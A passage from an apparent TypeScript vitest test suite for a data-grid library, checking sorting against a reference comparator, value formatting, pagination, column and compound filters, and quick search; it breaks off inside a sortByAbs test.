import { describe, expect, it } from 'vitest';
import { formatCellValue, getCellValue, paginateRows } from '../data-pipeline.js';
import { applyFilters, compileColumnFilter, evaluateCompoundFilter, filterRows } from '../filter-apply.js';
import { sortRows } from '../sort-rows.js';
import type {
  ColumnDef,
  ColumnFilter,
  CompoundFilter,
  FilterOperator,
  GridRow,
  SortModelItem,
} from '../types.js';
import { FormulaEngine, isFormulaError } from '../formula-engine';
import { parseFloatingFilter } from '../internal/floating-text.js';
import { getFieldValue } from '../field-path.js';
import { GridEngine, computeAggregation, createEnterprisePipelineHook, detectDelimiter, exportToHTML, exportToMarkdown, computeSmartFill, exportToCSV, exportToXlsxBytes, exportWorkbookToXlsxBytes, importFromCSV, importFromXlsx, serializeRangeToTSV, coercePastedValue, toISODate } from '../index.js';
import { buildPivotTable } from '../enterprise-engine.js';

type Rec = Record<string, unknown>;

// ---------- helpers ----------

/** Seeded PRNG (mulberry32) so every failure is reproducible. */
function prng(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

function pick<V>(rnd: () => number, items: readonly V[]): V {
  return items[Math.floor(rnd() * items.length)];
}

function mkRows(records: Rec[]): GridRow<Rec>[] {
  return records.map((data, i) => ({ id: i, data, kind: 'data' as const }));
}

const col = (key: string, extra: Partial<ColumnDef<Rec>> = {}): ColumnDef<Rec> => ({
  key,
  title: key,
  ...extra,
});

const ids = (rows: GridRow<Rec>[]): Array<string | number> => rows.map((r) => r.id);

// ---------- reference sort (slow, obviously correct) ----------

const REF_COLLATOR = new Intl.Collator(undefined, { numeric: true, sensitivity: 'base' });

function refText(v: unknown): string {
  return v instanceof Date ? v.toISOString() : String(v);
}

function refIsNull(v: unknown): boolean {
  return v === null || v === undefined || v === '';
}

function refValue(row: GridRow<Rec>, c: ColumnDef<Rec>): unknown {
  if (c.valueGetter) return c.valueGetter(row);
  return row.data[c.field ?? c.key];
}

/** Reference: a column is "numeric" when every non-null value is a number, boolean or Date. */
function refSort(
  rows: GridRow<Rec>[],
  columns: ColumnDef<Rec>[],
  model: SortModelItem[]
): GridRow<Rec>[] {
  type Plan = { dir: number; nullsFirst: boolean; vals: unknown[]; col: ColumnDef<Rec>; numeric: boolean };
  const plans: Plan[] = [];
  for (const m of model) {
    const c = columns.find((x) => x.key === m.colKey);
    if (!c) continue;
    const vals = rows.map((r) => refValue(r, c));
    const numeric = vals.every(
      (v) => refIsNull(v) || typeof v === 'number' || typeof v === 'boolean' || v instanceof Date
    );
    plans.push({
      dir: m.direction === 'asc' ? 1 : -1,
      nullsFirst: m.nullsPosition === 'first',
      vals,
      col: c,
      numeric,
    });
  }
  if (plans.length === 0) return rows;

  const nullish = (v: unknown, numeric: boolean, custom: boolean): boolean => {
    if (refIsNull(v)) return true;
    if (custom) return false;
    if (typeof v === 'number' && Number.isNaN(v)) return true;
    if (v instanceof Date && Number.isNaN(v.getTime())) return true;
    void numeric;
    return false;
  };
  const toNum = (v: unknown): number =>
    typeof v === 'number' ? v : v instanceof Date ? v.getTime() : v ? 1 : 0;

  const order = rows.map((_, i) => i);
  order.sort((a, b) => {
    for (const p of plans) {
      const va = p.vals[a];
      const vb = p.vals[b];
      const custom = Boolean(p.col.comparator);
      const na = nullish(va, p.numeric, custom);
      const nb = nullish(vb, p.numeric, custom);
      if (na || nb) {
        if (na && nb) continue;
        return na === p.nullsFirst ? -1 : 1;
      }
      let d: number;
      if (p.col.comparator) d = p.dir * p.col.comparator(va, vb, rows[a], rows[b]);
      else if (p.numeric) d = p.dir * (toNum(va) - toNum(vb));
      else d = p.dir * REF_COLLATOR.compare(refText(va), refText(vb));
      if (d) return d;
    }
    return a - b;
  });
  return order.map((i) => rows[i]);
}

// ---------- random value generators ----------

const WORDS = ['alpha', 'Beta', 'gamma', 'Delta', 'item', 'Item', 'ITEM', 'zed', 'a', 'b', 'apple', 'Apple'];
const NON_ASCII = ['éclair', 'eclair', 'Zoë', 'zoe', 'naïve', 'naive', '日本', '中文', '東京', 'ñandú', 'Ångström', 'angstrom', 'über'];

function asciiString(rnd: () => number): string {
  const w = pick(rnd, WORDS);
  const r = rnd();
  if (r < 0.3) return w;
  if (r < 0.7) return `${w}${Math.floor(rnd() * 120)}`;
  if (r < 0.85) return `${w} ${Math.floor(rnd() * 15)}`;
  if (r < 0.92) return `${w}${String(Math.floor(rnd() * 10)).padStart(3, '0')}`;
  return `${w} ${pick(rnd, WORDS)} ${Math.floor(rnd() * 30)}`;
}

function nullish(rnd: () => number): unknown {
  return pick(rnd, [null, undefined, ''] as const);
}

type Kind = 'number' | 'ascii' | 'unicode' | 'mixed' | 'date' | 'boolean' | 'nulls' | 'nan' | 'dups';

function genValue(rnd: () => number, kind: Kind): unknown {
  switch (kind) {
    case 'number':
      return rnd() < 0.5 ? Math.floor(rnd() * 2000) - 1000 : Math.round(rnd() * 1e4) / 100;
    case 'ascii':
      return asciiString(rnd);
    case 'unicode':
      return rnd() < 0.3 ? asciiString(rnd) : pick(rnd, NON_ASCII) + (rnd() < 0.4 ? String(Math.floor(rnd() * 20)) : '');
    case 'mixed':
      return rnd() < 0.45 ? Math.round((rnd() * 400 - 100) * 100) / 100 : rnd() < 0.1 ? new Date(Date.UTC(2020, 0, 1) + Math.floor(rnd() * 90) * 86400000) : asciiString(rnd);
    case 'date':
      return new Date(Date.UTC(2020, 0, 1) + Math.floor(rnd() * 400) * 86400000);
    case 'boolean':
      return rnd() < 0.5;
    case 'nulls':
      return rnd() < 0.6 ? nullish(rnd) : rnd() < 0.5 ? Math.floor(rnd() * 30) : asciiString(rnd);
    case 'nan':
      return rnd() < 0.3 ? NaN : rnd() < 0.2 ? null : Math.floor(rnd() * 50);
    case 'dups':
      return pick(rnd, [1, 2, 3]);
  }
}

const KINDS: Kind[] = ['number', 'ascii', 'unicode', 'mixed', 'date', 'boolean', 'nulls', 'nan', 'dups'];

describe('sortRows vs reference comparator (property tests)', () => {
  for (const kind of KINDS) {
    it(`single key, ${kind} values, both directions and null placements`, () => {
      const rnd = prng(1000 + KINDS.indexOf(kind));
      let datasets = 0;
      for (let iter = 0; iter < 40; iter++) {
        const n = 2 + Math.floor(rnd() * 120);
        const rows = mkRows(Array.from({ length: n }, () => ({ v: genValue(rnd, kind) })));
        const cols = [col('v')];
        for (const direction of ['asc', 'desc'] as const) {
          for (const nullsPosition of [undefined, 'first', 'last'] as const) {
            const model: SortModelItem[] = [{ colKey: 'v', direction, nullsPosition }];
            const got = ids(sortRows(rows, cols, model));
            const want = ids(refSort(rows, cols, model));
            expect(got, `${kind} iter=${iter} ${direction} ${nullsPosition}`).toEqual(want);
            datasets++;
          }
        }
      }
      expect(datasets).toBe(240);
    });
  }

  it('multi-key (1 to 3) sorts over random column kinds, with comparator and valueGetter columns', () => {
    const rnd = prng(424242);
    let checks = 0;
    for (let iter = 0; iter < 300; iter++) {
      const n = 2 + Math.floor(rnd() * 90);
      const kinds = [pick(rnd, KINDS), pick(rnd, KINDS), pick(rnd, KINDS), pick(rnd, KINDS)];
      const rows = mkRows(
        Array.from({ length: n }, () => ({
          c0: genValue(rnd, kinds[0]),
          c1: genValue(rnd, kinds[1]),
          c2: genValue(rnd, kinds[2]),
          c3: genValue(rnd, kinds[3]),
        }))
      );
      const cols: ColumnDef<Rec>[] = [
        col('c0'),
        col('c1', { valueGetter: (r) => r.data.c1 }),
        // Custom comparator: compare by string length then lexicographically
        col('c2', {
          comparator: (a, b) => {
            const sa = String(a);
            const sb = String(b);
            return sa.length - sb.length || (sa < sb ? -1 : sa > sb ? 1 : 0);
          },
        }),
        col('c3', { field: 'c3' }),
      ];
      const keyCount = 1 + Math.floor(rnd() * 3);
      const pool = ['c0', 'c1', 'c2', 'c3'];
      const model: SortModelItem[] = [];
      for (let k = 0; k < keyCount; k++) {
        const colKey = pool.splice(Math.floor(rnd() * pool.length), 1)[0];
        model.push({
          colKey,
          direction: rnd() < 0.5 ? 'asc' : 'desc',
          nullsPosition: pick(rnd, [undefined, 'first', 'last'] as const),
        });
      }
      const got = ids(sortRows(rows, cols, model));
      const want = ids(refSort(rows, cols, model));
      expect(got, `iter=${iter} kinds=${kinds.join(',')} model=${JSON.stringify(model)}`).toEqual(want);
      checks++;
    }
    expect(checks).toBe(300);
  });

  it('is stable: tied rows keep their input order, in both directions', () => {
    const rnd = prng(77);
    const rows = mkRows(Array.from({ length: 500 }, (_, i) => ({ g: Math.floor(rnd() * 4), seq: i })));
    for (const direction of ['asc', 'desc'] as const) {
      const sorted = sortRows(rows, [col('g')], [{ colKey: 'g', direction }]);
      for (let i = 1; i < sorted.length; i++) {
        const a = sorted[i - 1].data;
        const b = sorted[i].data;
        if (a.g === b.g) expect(a.seq as number).toBeLessThan(b.seq as number);
        else expect(direction === 'asc' ? (a.g as number) < (b.g as number) : (a.g as number) > (b.g as number)).toBe(true);
      }
    }
  });

  it('keeps ties stable on string columns that collate equal (case and accent variants)', () => {
    const rows = mkRows(['b', 'B', 'a', 'A', 'a', 'é', 'e', 'E'].map((s) => ({ s })));
    const sorted = sortRows(rows, [col('s')], [{ colKey: 's', direction: 'asc' }]);
    expect(ids(sorted)).toEqual(ids(refSort(rows, [col('s')], [{ colKey: 's', direction: 'asc' }])));
    // all the a-variants come first in input order
    expect(ids(sorted).slice(0, 2)).toEqual([2, 3]);
  });

  it('natural order: item2 before item10, case-insensitive, leading zeros', () => {
    const rows = mkRows(['item10', 'Item2', 'item1', 'ITEM20', 'item02'].map((s) => ({ s })));
    const sorted = sortRows(rows, [col('s')], [{ colKey: 's', direction: 'asc' }]);
    expect(sorted.map((r) => r.data.s)).toEqual(['item1', 'Item2', 'item02', 'item10', 'ITEM20']);
  });

  it('nulls last by default regardless of direction, first on request', () => {
    const rows = mkRows([{ v: 2 }, { v: null }, { v: 1 }, { v: undefined }, { v: '' }, { v: 3 }]);
    const asc = sortRows(rows, [col('v')], [{ colKey: 'v', direction: 'asc' }]);
    expect(asc.map((r) => r.data.v)).toEqual([1, 2, 3, null, undefined, '']);
    const desc = sortRows(rows, [col('v')], [{ colKey: 'v', direction: 'desc' }]);
    expect(desc.map((r) => r.data.v)).toEqual([3, 2, 1, null, undefined, '']);
    const first = sortRows(rows, [col('v')], [{ colKey: 'v', direction: 'asc', nullsPosition: 'first' }]);
    expect(first.map((r) => r.data.v)).toEqual([null, undefined, '', 1, 2, 3]);
  });

  it('booleans: false before true; dates by time', () => {
    const b = mkRows([{ v: true }, { v: false }, { v: true }, { v: false }]);
    expect(sortRows(b, [col('v')], [{ colKey: 'v', direction: 'asc' }]).map((r) => r.data.v)).toEqual([
      false, false, true, true,
    ]);
    const d = mkRows([
      { v: new Date('2024-03-01') },
      { v: new Date('2023-01-01') },
      { v: new Date('2025-01-01') },
    ]);
    expect(sortRows(d, [col('v')], [{ colKey: 'v', direction: 'desc' }]).map((r) => (r.data.v as Date).getUTCFullYear())).toEqual([
      2025, 2024, 2023,
    ]);
  });

  it('NaN and invalid dates sort as blanks in every column shape', () => {
    const num = mkRows([{ v: NaN }, { v: 5 }, { v: 1 }]);
    expect(sortRows(num, [col('v')], [{ colKey: 'v', direction: 'asc' }]).map((r) => r.data.v)).toEqual([1, 5, NaN]);
    const mixed = mkRows([{ v: NaN }, { v: 'o' }, { v: 'a' }, { v: 3 }]);
    expect(
      sortRows(mixed, [col('v')], [{ colKey: 'v', direction: 'asc' }]).map((r) => r.id)
    ).toEqual([3, 2, 1, 0]);
    const dates = mkRows([{ v: new Date('nope') }, { v: new Date('2024-01-01') }, { v: new Date('2020-01-01') }]);
    expect(sortRows(dates, [col('v')], [{ colKey: 'v', direction: 'asc' }]).map((r) => r.id)).toEqual([2, 1, 0]);
  });

  it('very long digit runs still sort numerically within ASCII strings', () => {
    const rows = mkRows(['x' + '9'.repeat(60), 'xa', 'x' + '1'.repeat(55), 'x5'].map((s) => ({ s })));
    const model: SortModelItem[] = [{ colKey: 's', direction: 'asc' }];
    expect(ids(sortRows(rows, [col('s')], model))).toEqual(ids(refSort(rows, [col('s')], model)));
  });

  it('returns the input array when there is nothing to sort', () => {
    const rows = mkRows([{ v: 2 }, { v: 1 }]);
    expect(sortRows(rows, [col('v')], [])).toBe(rows);
    expect(sortRows(rows, [col('v')], [{ colKey: 'missing', direction: 'asc' }])).toBe(rows);
    const one = mkRows([{ v: 1 }]);
    expect(sortRows(one, [col('v')], [{ colKey: 'v', direction: 'asc' }])).toBe(one);
  });

  it('does not mutate its input', () => {
    const rows = mkRows([{ v: 3 }, { v: 1 }, { v: 2 }]);
    const copy = rows.slice();
    sortRows(rows, [col('v')], [{ colKey: 'v', direction: 'asc' }]);
    expect(rows).toEqual(copy);
  });

  it('reads each cell once per row for a plain sort key (valueGetter call count)', () => {
    let calls = 0;
    const rows = mkRows(Array.from({ length: 200 }, (_, i) => ({ v: (i * 37) % 101 })));
    const c = col('v', { valueGetter: (r) => { calls++; return r.data.v; } });
    sortRows(rows, [c], [{ colKey: 'v', direction: 'asc' }]);
    expect(calls).toBe(200);
  });

  it('custom comparator receives raw values and both rows, and direction flips it', () => {
    const seen: Array<[unknown, unknown, unknown, unknown]> = [];
    const c = col('v', {
      comparator: (a, b, ra, rb) => {
        seen.push([a, b, ra.id, rb.id]);
        return (a as number) - (b as number);
      },
    });
    const rows = mkRows([{ v: 3 }, { v: 1 }, { v: 2 }]);
    expect(sortRows(rows, [c], [{ colKey: 'v', direction: 'desc' }]).map((r) => r.data.v)).toEqual([3, 2, 1]);
    expect(seen.length).toBeGreaterThan(0);
    for (const [a, b, ra, rb] of seen) {
      expect(a).toBe(rows[ra as number].data.v);
      expect(b).toBe(rows[rb as number].data.v);
    }
  });
});

describe('getCellValue / formatCellValue / paginateRows', () => {
  const row: GridRow<Rec> = { id: 1, data: { a: 1, 'dot.key': 'literal', nested: { x: { y: 7 } }, nul: null } };
  it('reads field, key, valueGetter, dot paths and literal dotted keys', () => {
    expect(getCellValue(row, col('a'))).toBe(1);
    expect(getCellValue(row, col('z', { field: 'a' }))).toBe(1);
    expect(getCellValue(row, col('a', { valueGetter: () => 'g' }))).toBe('g');
    expect(getCellValue(row, col('nested.x.y'))).toBe(7);
    expect(getCellValue(row, col('dot.key'))).toBe('literal');
    expect(getCellValue(row, col('nested.q.y'))).toBeUndefined();
    expect(getCellValue(row, col('nul.x'))).toBeUndefined();
    expect(getCellValue(row, col('missing'))).toBeUndefined();
  });

  it('formats by data type', () => {
    const r = row;
    expect(formatCellValue(1234.5, r, col('a', { dataType: 'currency' }))).toBe('$1,234.50');
    expect(formatCellValue(0.256, r, col('a', { dataType: 'percent' }))).toBe('25.6%');
    expect(formatCellValue(0.256, r, col('a', { dataType: 'percent', decimals: 0 }))).toBe('26%');
    expect(formatCellValue(1234567, r, col('a', { dataType: 'number' }))).toBe('1,234,567');
    expect(formatCellValue(1.5, r, col('a', { dataType: 'number', decimals: 2 }))).toBe('1.50');
    expect(formatCellValue('2024-05-06T10:00:00Z', r, col('a', { dataType: 'date' }))).toBe('2024-05-06');
    expect(formatCellValue('not a date', r, col('a', { dataType: 'date' }))).toBe('not a date');
    expect(formatCellValue(true, r, col('a', { dataType: 'boolean' }))).toBe('true');
    expect(formatCellValue(null, r, col('a', { dataType: 'number' }))).toBe('');
    expect(formatCellValue('abc', r, col('a', { dataType: 'number' }))).toBe('abc');
    expect(formatCellValue(1, r, col('a', { valueFormatter: (v) => `<${v}>` }))).toBe('<1>');
  });

  it('paginates and clamps', () => {
    const rows = mkRows(Array.from({ length: 25 }, (_, i) => ({ i })));
    const off = paginateRows(rows, { enabled: false, pageIndex: 3, pageSize: 10 });
    expect(off.pageRows).toBe(rows);
    expect(off.pageCount).toBe(1);
    expect(off.clampedPageIndex).toBe(0);
    const p = paginateRows(rows, { enabled: true, pageIndex: 2, pageSize: 10 });
    expect(p.pageRows).toHaveLength(5);
    expect(p.pageCount).toBe(3);
    expect(paginateRows(rows, { enabled: true, pageIndex: 99, pageSize: 10 }).clampedPageIndex).toBe(2);
    expect(paginateRows(rows, { enabled: true, pageIndex: -4, pageSize: 10 }).clampedPageIndex).toBe(0);
    expect(paginateRows(rows, { enabled: true, pageIndex: 0, pageSize: 0 }).pageRows).toHaveLength(1);
    expect(paginateRows([], { enabled: true, pageIndex: 5, pageSize: 10 })).toEqual({
      pageRows: [],
      pageCount: 1,
      clampedPageIndex: 0,
    });
  });
});

// ---------- filters ----------

describe('compileColumnFilter', () => {
  const textCol = col('t');
  const run = (filter: ColumnFilter, values: unknown[], c: ColumnDef<Rec> = textCol): boolean[] => {
    const p = compileColumnFilter(filter, c);
    return values.map((v) => p({ id: 0, data: { t: v } }));
  };
  const op = (operator: FilterOperator, value?: unknown, extra: Partial<ColumnFilter> = {}): ColumnFilter => ({
    colKey: 't',
    operator,
    value,
    ...extra,
  });

  it('contains / notContains / startsWith / endsWith are case-insensitive by default', () => {
    const vals = ['Hello World', 'hello', 'WORLD', 'xyz', null, '', undefined];
    expect(run(op('contains', 'WOR'), vals)).toEqual([true, false, true, false, false, false, false]);
    expect(run(op('notContains', 'wor'), vals)).toEqual([false, true, false, true, false, false, false]);
    expect(run(op('startsWith', 'HEL'), vals)).toEqual([true, true, false, false, false, false, false]);
    expect(run(op('endsWith', 'LD'), vals)).toEqual([true, false, true, false, false, false, false]);
  });

  it('caseSensitive applies to every text operator', () => {
    const vals = ['Hello', 'hello'];
    expect(run(op('contains', 'He', { caseSensitive: true }), vals)).toEqual([true, false]);
    expect(run(op('notContains', 'He', { caseSensitive: true }), vals)).toEqual([false, true]);
    expect(run(op('startsWith', 'h', { caseSensitive: true }), vals)).toEqual([false, true]);
    expect(run(op('endsWith', 'O', { caseSensitive: true }), vals)).toEqual([false, false]);
    expect(run(op('equals', 'Hello', { caseSensitive: true }), vals)).toEqual([true, false]);
    expect(run(op('equals', 'Hello'), vals)).toEqual([true, true]);
    expect(run(op('notEquals', 'Hello', { caseSensitive: true }), vals)).toEqual([false, true]);
    expect(run(op('regex', '^H', { caseSensitive: true }), vals)).toEqual([true, false]);
    expect(run(op('regex', '^H'), vals)).toEqual([true, true]);
  });

  it('equals / notEquals with numbers, numeric strings and text', () => {
    expect(run(op('equals', 5), [5, '5', 5.0, 6, 'five'])).toEqual([true, true, true, false, false]);
    expect(run(op('equals', '5'), [5, '5', 6])).toEqual([true, true, false]);
    expect(run(op('notEquals', 5), [5, '5', 6, 'five'])).toEqual([false, false, true, true]);
    expect(run(op('equals', 'bob'), ['Bob', 'bobby'])).toEqual([true, false]);
  });

  it('equals does not match unrelated text that merely parses as a date', () => {
    // Regression: V8 Date.parse('Item 1') and Date.parse('Foo 1') are the same instant
    expect(run(op('equals', 'Item 1'), ['Item 1', 'Foo 1', 'Room 1'])).toEqual([true, false, false]);
    expect(run(op('notEquals', 'Item 1'), ['Item 1', 'Foo 1'])).toEqual([false, true]);
  });

  it('gt/gte/lt/lte compare numerically (numeric strings too) and fall back to text', () => {
    const vals = [1, 5, 10, '7', 'abc', null, ''];
    // non-numeric text falls back to a lexicographic compare ('abc' > '5')
    expect(run(op('gt', 5), vals)).toEqual([false, false, true, true, true, false, false]);
    expect(run(op('gte', 5), vals)).toEqual([false, true, true, true, true, false, false]);
    expect(run(op('lt', '7'), vals)).toEqual([true, true, false, false, false, false, false]);
    expect(run(op('lte', 7), vals)).toEqual([true, true, false, true, false, false, false]);
    // numeric strings compare as numbers, not text: '9' < 10
    expect(run(op('lt', 10), ['9'])).toEqual([true]);
    // text target: lexicographic, case-insensitive
    expect(run(op('gt', 'b'), ['A', 'c', 'B'])).toEqual([false, true, false]);
  });

  it('compares dates given as ISO strings, Date objects and timestamps', () => {
    const vals = [new Date('2024-01-10'), '2024-03-01', '2023-12-31', new Date('2024-02-15').getTime()];
    expect(run(op('gt', '2024-01-31'), vals)).toEqual([false, true, false, true]);
    expect(run(op('lte', '2024-01-10'), vals)).toEqual([true, false, true, false]);
    expect(run(op('equals', '2024-01-10'), vals)).toEqual([true, false, false, false]);
    expect(run(op('between', '2024-01-01', { valueTo: '2024-02-28' }), vals)).toEqual([true, false, false, true]);
  });

  it('between is inclusive, swaps reversed bounds and rejects blanks and junk', () => {
    const vals = [1, 5, 10, 11, '6', 'x', null, ''];
    expect(run(op('between', 5, { valueTo: 10 }), vals)).toEqual([false, true, true, false, true, false, false, false]);
    expect(run(op('between', 10, { valueTo: 5 }), vals)).toEqual([false, true, true, false, true, false, false, false]);
    expect(run(op('between', 'abc', { valueTo: 10 }), [5])).toEqual([false]);
    expect(run(op('between', 5), [5])).toEqual([false]);
  });

  it('in / notIn, with null matching blanks', () => {
    const vals = ['a', 'b', null, undefined, '', 'c'];
    expect(run(op('in', ['a', 'c']), vals)).toEqual([true, false, false, false, false, true]);
    expect(run(op('in', ['a', null]), vals)).toEqual([true, false, true, true, true, false]);
    expect(run(op('in', ['a', '']), vals)).toEqual([true, false, true, true, true, false]);
    expect(run(op('notIn', ['a', 'c']), vals)).toEqual([false, true, true, true, true, false]);
    expect(run(op('notIn', ['a', null]), vals)).toEqual([false, true, false, false, false, true]);
    expect(run(op('in', 'a'), ['a', 'b'])).toEqual([true, false]);
    expect(run(op('in', []), ['a', null])).toEqual([false, false]);
    expect(run(op('in', [1, 2]), [1, 3, '1'])).toEqual([true, false, false]);
  });

  it('isEmpty / isNotEmpty treat null, undefined and empty string as empty (but not 0 or false)', () => {
    const vals = [null, undefined, '', 0, false, ' ', 'x'];
    expect(run(op('isEmpty'), vals)).toEqual([true, true, true, false, false, false, false]);
    expect(run(op('isNotEmpty'), vals)).toEqual([false, false, false, true, true, true, true]);
  });

  it('regex matches, honours flags, and an invalid pattern matches nothing', () => {
    expect(run(op('regex', '^a.c$'), ['abc', 'ABC', 'abcd', null])).toEqual([true, true, false, false]);
    expect(run(op('regex', '(unclosed'), ['abc', '(unclosed'])).toEqual([false, false]);
    expect(run(op('regex', '\\d{3}'), [12345, 12, '9a99'])).toEqual([true, false, false]);
  });

  it('unknown column keys and unknown operators do not filter', () => {
    expect(compileColumnFilter(op('contains', 'x'), undefined)({ id: 1, data: {} })).toBe(true);
    expect(run({ colKey: 't', operator: 'bogus' as FilterOperator, value: 1 }, ['a'])).toEqual([true]);
  });

  it('uses valueGetter and dot paths for the compared value', () => {
    const c = col('t', { valueGetter: (r) => (r.data.t as string).toUpperCase() });
    expect(run(op('equals', 'ABC', { caseSensitive: true }), ['abc'], c)).toEqual([true]);
    const p = compileColumnFilter({ colKey: 'a.b', operator: 'equals', value: 3 }, col('a.b'));
    expect(p({ id: 1, data: { a: { b: 3 } } })).toBe(true);
  });
});

describe('filterRows', () => {
  const columns: ColumnDef<Rec>[] = [
    col('name'),
    col('age', { dataType: 'number' }),
    col('city'),
    col('spark', { dataType: 'sparkline' }),
  ];
  const rows = mkRows([
    { name: 'Alice Smith', age: 30, city: 'Dublin', spark: [1, 2, 3] },
    { name: 'Bob Jones', age: 45, city: 'Belfast', spark: [9, 9, 9] },
    { name: 'Carol Smith', age: 28, city: 'Cork', spark: [] },
    { name: 'Dan', age: null, city: '', spark: [] },
  ]);
  const f = (
    filters: ColumnFilter[] = [],
    compound: CompoundFilter | null = null,
    search = '',
    cache?: WeakMap<object, string>
  ) => ids(applyFilters(rows, columns, filters, compound, search, cache));

  it('takes a query, so a grid state or a server request can be passed as it is', () => {
    const request = {
      filters: [{ colKey: 'city', operator: 'notEquals', value: 'Cork' }],
      compoundFilter: { logic: 'OR', conditions: [{ colKey: 'name', operator: 'startsWith', value: 'A' }, { colKey: 'name', operator: 'startsWith', value: 'C' }] },
      quickSearch: 'smith',
      startRow: 0,
      endRow: 10,
    } as const;
    // The compound filter applies too: Carol is cut by the city filter, Bob by the compound filter
    expect(ids(filterRows(rows, columns, request as never))).toEqual([0]);
    expect(ids(filterRows(rows, columns, { quickSearch: 'smith' }, { ignoreAccents: true }))).toEqual([0, 2]);
  });

  it('returns the same array when nothing is active', () => {
    expect(filterRows(rows, columns, {})).toBe(rows);
    expect(filterRows(rows, columns, { quickSearch: '   ' })).toBe(rows);
    expect(filterRows(rows, columns, { compoundFilter: { logic: 'AND', conditions: [] } })).toBe(rows);
  });

  it('ANDs several column filters', () => {
    expect(f([{ colKey: 'name', operator: 'contains', value: 'smith' }, { colKey: 'age', operator: 'gt', value: 29 }])).toEqual([0]);
  });

  it('nested compound AND/OR', () => {
    const tree: CompoundFilter = {
      logic: 'OR',
      conditions: [
        { colKey: 'city', operator: 'equals', value: 'cork' },
        {
          logic: 'AND',
          conditions: [
            { colKey: 'name', operator: 'contains', value: 'smith' },
            { colKey: 'age', operator: 'gte', value: 30 },
          ],
        },
      ],
    };
    expect(f([], tree)).toEqual([0, 2]);
    const deeper: CompoundFilter = {
      logic: 'AND',
      conditions: [tree, { logic: 'OR', conditions: [{ colKey: 'age', operator: 'lt', value: 29 }, { colKey: 'age', operator: 'gt', value: 100 }] }],
    };
    expect(f([], deeper)).toEqual([2]);
    // column filters AND with the compound tree
    expect(f([{ colKey: 'city', operator: 'equals', value: 'dublin' }], tree)).toEqual([0]);
    // empty nested group is vacuously true
    expect(f([], { logic: 'OR', conditions: [{ logic: 'AND', conditions: [] }, { colKey: 'city', operator: 'equals', value: 'zzz' }] })).toEqual([0, 1, 2, 3]);
  });

  it('evaluateCompoundFilter agrees with the compiled path', () => {
    const map = new Map(columns.map((c) => [c.key, c]));
    const tree: CompoundFilter = {
      logic: 'OR',
      conditions: [
        { colKey: 'city', operator: 'equals', value: 'cork' },
        { logic: 'AND', conditions: [{ colKey: 'age', operator: 'gt', value: 40 }, { colKey: 'name', operator: 'startsWith', value: 'b' }] },
      ],
    };
    const viaEval = rows.filter((r) => evaluateCompoundFilter(r, tree, map)).map((r) => r.id);
    expect(viaEval).toEqual(f([], tree));
    expect(evaluateCompoundFilter(rows[0], { logic: 'AND', conditions: [] }, map)).toBe(true);
  });

  it('quick search needs every token to hit somewhere in the row', () => {
    expect(f([], null, 'smith')).toEqual([0, 2]);
    expect(f([], null, 'smith dublin')).toEqual([0]);
    expect(f([], null, 'dublin smith')).toEqual([0]);
    expect(f([], null, 'smith belfast')).toEqual([]);
    expect(f([], null, '  ALICE   ')).toEqual([0]);
    expect(f([], null, '45')).toEqual([1]);
  });

  it('quick search ignores sparkline columns and blank cells', () => {
    expect(f([], null, '9')).toEqual([]);
    expect(f([], null, 'null')).toEqual([]);
  });

  it('quick search does not match text across cell boundaries', () => {
    const r = mkRows([{ name: 'ab', age: 'cd', city: 'x' }]);
    expect(filterRows(r, columns, { quickSearch: 'bc' })).toEqual([]);
  });

  it('quick search combines with column filters', () => {
    expect(f([{ colKey: 'age', operator: 'lt', value: 40 }], null, 'smith')).toEqual([0, 2]);
    expect(f([{ colKey: 'age', operator: 'gt', value: 40 }], null, 'smith')).toEqual([]);
  });

  it('search cache gives identical results to no cache across repeated queries', () => {
    const cache = new WeakMap<object, string>();
    for (const q of ['smith', 'smi', 'smith d', 'bob', '', 'zzz', 'cork', 'smith']) {
      expect(f([], null, q, cache)).toEqual(f([], null, q));
    }
  });

  it('search cache does not serve stale text after a row data object is replaced', () => {
    const cache = new WeakMap<object, string>();
    const local = mkRows([{ name: 'Alice', age: 1, city: 'a' }, { name: 'Bob', age: 2, city: 'b' }]);
    expect(ids(applyFilters(local, columns, [], null, 'alice', cache))).toEqual([0]);
    // Replace row 0's data object (what updateCell does): cache key is the new object
    const next = local.slice();
    next[0] = { ...local[0], data: { name: 'Zed', age: 1, city: 'a' } };
    expect(ids(applyFilters(next, columns, [], null, 'alice', cache))).toEqual([]);
    expect(ids(applyFilters(next, columns, [], null, 'zed', cache))).toEqual([0]);
  });

  it('search cache is keyed to the data object, so a different column set needs a fresh cache', () => {
    const cache = new WeakMap<object, string>();
    const local = mkRows([{ name: 'Alice', age: 1, city: 'Paris' }]);
    expect(ids(applyFilters(local, [col('name')], [], null, 'paris', cache))).toEqual([]);
    // Same cache, different columns: documents that callers (GridEngine) must reset the cache per column set
    expect(ids(filterRows(local, columns, { quickSearch: 'paris' }))).toEqual([0]);
  });

  it('random equivalence: filterRows equals a straightforward per-row evaluation', () => {
    const rnd = prng(31337);
    const ops: FilterOperator[] = ['contains', 'notContains', 'equals', 'notEquals', 'startsWith', 'endsWith', 'gt', 'gte', 'lt', 'lte', 'in', 'notIn', 'isEmpty', 'isNotEmpty'];
    for (let iter = 0; iter < 60; iter++) {
      const data = mkRows(
        Array.from({ length: 40 }, () => ({
          name: pick(rnd, ['ann', 'Bob', 'cy', 'dee', '', null, 'ann2']),
          age: pick(rnd, [1, 2, 3, 10, 20, null, '5']),
          city: pick(rnd, ['x', 'y', 'z', '']),
        }))
      );
      const filters: ColumnFilter[] = [];
      for (let k = 0; k < 1 + Math.floor(rnd() * 2); k++) {
        const colKey = pick(rnd, ['name', 'age', 'city']);
        const operator = pick(rnd, ops);
        const value = operator === 'in' || operator === 'notIn' ? [pick(rnd, ['ann', 1, 'x', null])] : pick(rnd, ['a', 'x', 2, 10, '3']);
        filters.push({ colKey, operator, value });
      }
      const expected = data.filter((r) => filters.every((fl) => compileColumnFilter(fl, columns.find((c) => c.key === fl.colKey))(r)));
      expect(ids(filterRows(data, columns, { filters }))).toEqual(ids(expected));
    }
  });
});

describe('sortByAbs', () => {
  const data = [-5, 3, -1, 4, null, 2].map((n, i) => ({ id: i, data: { n }, kind: 'data' }) as unknown as GridRow<{ n: number | null }>);
  const order = (extra: Partial<ColumnDef<{ n: number | null }>>, direction: 'asc' | 'desc') =>
